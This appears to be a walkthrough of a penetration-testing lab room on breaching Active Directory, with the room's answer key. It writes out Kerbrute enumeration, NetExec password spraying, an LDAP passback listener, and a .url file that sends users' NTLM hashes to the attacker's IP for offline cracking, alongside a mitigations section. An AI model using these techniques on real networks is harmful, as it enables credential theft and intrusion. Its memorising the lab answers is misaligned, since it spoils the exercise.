# Jr. Pen. 14.3. Intro to AD Breaching

### Task 1 - Introduction

In this room, we will explore several common techniques attackers use to gain that initial foothold. Starting with nothing more than network access, we will work through a natural attack progression, from reconnaissance and credential hunting through to password spraying and authentication coercion, to obtain valid AD credentials.

### Task 2 - Active Directory Breaches

Active Directory (AD) breaching is the initial step of an AD attack chain focused on obtaining valid domain credentials from scratch, a critical foothold because even a low-privileged domain account unlocks rich directory enumeration (users, groups, computers, policies, and trusts) that exposes escalation paths toward Domain Admin. Common breaching targets across the AD attack surface include SMB (TCP 445) for shares and spraying, LDAP (TCP 389/636) for directory queries and stored bind credentials, HTTP/HTTPS for exposed configs or portals, Kerberos (TCP/UDP 88) for username validation and ticket attacks, and DNS (TCP/UDP 53) for resolving key infrastructure. Engagements typically start either **unauthenticated** (black-box, requiring enumeration, spraying, or coercion to get initial credentials) or **authenticated** (grey-box, moving straight into domain enumeration and privilege escalation).

**Answer the questions below**

> What is the first phase of any AD attack chain?
> 

Breaching

> What service, running on TCP port 88, can be abused to validate whether usernames exist in the domain?
> 

Kerberos

### Task 3 - OSINT and Target Reconnaissance

Active Directory username enumeration begins by gathering employee names and naming conventions (such as `first.last`, `flast`, `first.l`, or `last.first`) from OSINT sources like LinkedIn, GitHub/GitLab, breach data, corporate team pages, and job postings to build a candidate username list. Those candidates are then validated against the target domain using **Kerbrute** (`kerbrute userenum -d <domain> --dc <dc_ip> <wordlist>`), which abuses Kerberos pre-authentication responses (`KDC_ERR_C_PRINCIPAL_UNKNOWN` versus a pre-authentication challenge) to confirm valid accounts without triggering account lockouts—though it still logs Event ID 4768 on the domain controller.

**Answer the questions below**

> How many valid usernames did Kerbrute discover?
> 

42

> What is the organisation's username format?
> 

first.last

### Task 4 - Credential Discovery

**Practical Exercise:** In your lab environment, there are two exposed services to investigate:

1. **An exposed Git repository:** Browse the repository and its commit history to find any credentials that have been committed. Navigate to [http://git.thm.loc/megacorp-admin/webapp-deploy](http://git.thm.loc/megacorp-admin/webapp-deploy) and see if you can find some passwords!
2. **A Jenkins instance:** Access the Jenkins dashboard and examine the build logs for any leaked credentials. Navigate to [http://ci.thm.loc/](http://ci.thm.loc/) (login with `admin:admin`) and see if you can get some more.

**Answer the questions below**

> What is the password for the svc.jenkins account found in the Git commit history?
> 

Jen5k1ns2025!

> What default password was leaked in the Jenkins build logs?
> 

MegaCorp01!

### Task 5 - Username Enumeration and Password Spraying

**Password spraying** tests a single common or predictable password (like seasonal patterns or company names with numbers) across many accounts before moving to the next password, unlike **brute-forcing**, which tests many passwords against one account and quickly triggers lockouts. Before spraying, check the domain's account lockout threshold and reset window (via `nxc smb <dc_ip> -u <user> -p <pass> --pass-pol` if you already have a credential, or conservatively spray one password at a time with delays). Using **NetExec (`nxc`)** over SMB (`nxc smb <dc_ip> -u clean_users.txt -p '<password>' --continue-on-success --jitter 2-5`), you can find valid logins (`[+]`), spot local admin access (`(Pwn3d!)`), ignore disabled accounts (`STATUS_ACCOUNT_DISABLED`), and stop immediately if you hit `STATUS_ACCOUNT_LOCKED_OUT`.

**Answer the questions below**

> How many accounts were cracked using the brute force attack?
> 

2

> Which is the first user account (alphabetically) that uses the default onboarding password?
> 

alice.moore

### Task 6 - Coercion Attacks

**Authentication coercion** (MITRE ATT&CK **T1187**) tricks a device or user into sending authentication material to an attacker-controlled listener rather than relying on credential discovery or password spraying:

- **LDAP Passback Attack:** Targets network devices (such as printers or MFPs) storing LDAP bind credentials for AD integration—often using default admin logins, unencrypted LDAP (port 389), unrotated secrets, or over-privileged service accounts. Pointing the device's LDAP server setting to your listener (`nc -lvnp 3489` for plaintext LDAP, or a rogue LDAP server if negotiated/TLS-wrapped) and triggering a connection test can leak the service account DN and plaintext password (verifiable via `nxc smb`).
- **File-Based Coercion (`.url`):** Places a crafted `@Shortcut.url` file (leading `@` sorts it near the top) on a writable SMB share with `IconFile=\\<TUN0_IP>\icons\icon.ico`. When a user browses the folder in Windows Explorer, Windows automatically attempts to fetch the icon over SMB without opening the file, leaking the user's **Net-NTLMv2** hash to **Responder** (`sudo responder -I tun0`), which can then be cracked offline with **Hashcat** (`m 5600`).
- **Advanced Coercion & Relaying:** Techniques like **PetitPotam**, **PrinterBug/SpoolSample**, and **DFSCoerce** can coerce high-value hosts or domain controllers, and captured authentications can be relayed rather than cracked.

**Answer the questions below**

> What is the Bind DN of the service account captured during the LDAP passback attack?
> 

CN=svc.ldap,OU=Service Accounts,DC=thm,DC=loc

> What is the plaintext password captured from the LDAP passback?
> 

Pr1ntBind2025!

> What is the cracked password for sarah.jones obtained through file-based coercion?
> 

Trustno1 

### Task 7 - Mitigations

Defensive mitigations for Active Directory breaching and credential-based attacks center on six core controls:

- **Secrets Management:** Store secrets in a dedicated vault (such as HashiCorp Vault, Azure Key Vault, or AWS Secrets Manager), use pre-commit scanners (TruffleHog, Gitleaks), audit full Git history rather than just latest commits, immediately rotate and invalidate exposed credentials, and redact/restrict CI/CD build logs.
- **Password Policies & Account Lockout:** Require 14+ character passwords, enforce custom banned-password lists against common or org-specific patterns, issue unique initial passwords per new account, balance lockout thresholds (commonly 5–10 attempts over a 30-minute window), and alert on distributed login failures across many accounts.
- **Device Hardening:** Replace default admin passwords on printers, MFPs, and IoT gear; use LDAPS (port 636) over plaintext LDAP (port 389); restrict admin panels to dedicated management/IP scopes; use read-only, least-privilege service accounts instead of privileged accounts; and include devices in asset/vulnerability tracking.
- **File Share Security:** Apply least-privilege write permissions, monitor shares for coercion file types (`.url`, `.lnk`, `.scf`, `desktop.ini`), and watch for suspicious new files followed by outbound SMB authentication bursts.
- **NTLM Hardening:** Disable NTLMv1 and enforce NTLMv2-only via Group Policy, require SMB signing to block relay attacks, block outbound TCP 445 at the perimeter firewall, and plan migration toward NTLM deprecation and Kerberos.
- **Network Segmentation & Access Control:** Isolate management interfaces and internal tools (like printers, Jenkins, or Git servers) on restricted VLANs/networks, and enforce MFA on remote access, email, and exposed services.

**Answer the questions below**

> What Group Policy setting can be configured to enforce NTLMv2 and refuse older LM and NTLM responses?
> 

Network Security: LAN Manager authentication level

> What port should be used instead of port 389 to ensure LDAP traffic is encrypted?
> 

636

### Task 8 - Conclusion

Let's recap what we covered in this room:

- **OSINT and reconnaissance:** We gathered potential usernames from public sources and validated them against the domain using Kerbrute, exploiting Kerberos pre-authentication behaviour to confirm which accounts exist without triggering lockouts.
- **Credential discovery:** We hunted for secrets in commonly exposed services. Git repositories with credentials buried in commit history and Jenkins instances leaking sensitive data through build logs.
- **Password spraying:** We took a single password and sprayed it across our validated username list using NetExec, staying below the lockout threshold while identifying accounts with weak or default passwords.
- **LDAP passback:** We exploited a misconfigured network printer by redirecting its LDAP authentication to our listener, capturing the stored service account credentials in plaintext.
- **File-based coercion:** We planted a malicious `.url` file on a writable share, forcing a user's machine to send its NTLMv2 hash to our Responder listener. We then cracked the hash offline with Hashcat to recover the plaintext password.

Each of these techniques gave us a different way in, and in a real engagement, you would use whichever combination the environment presents to you.
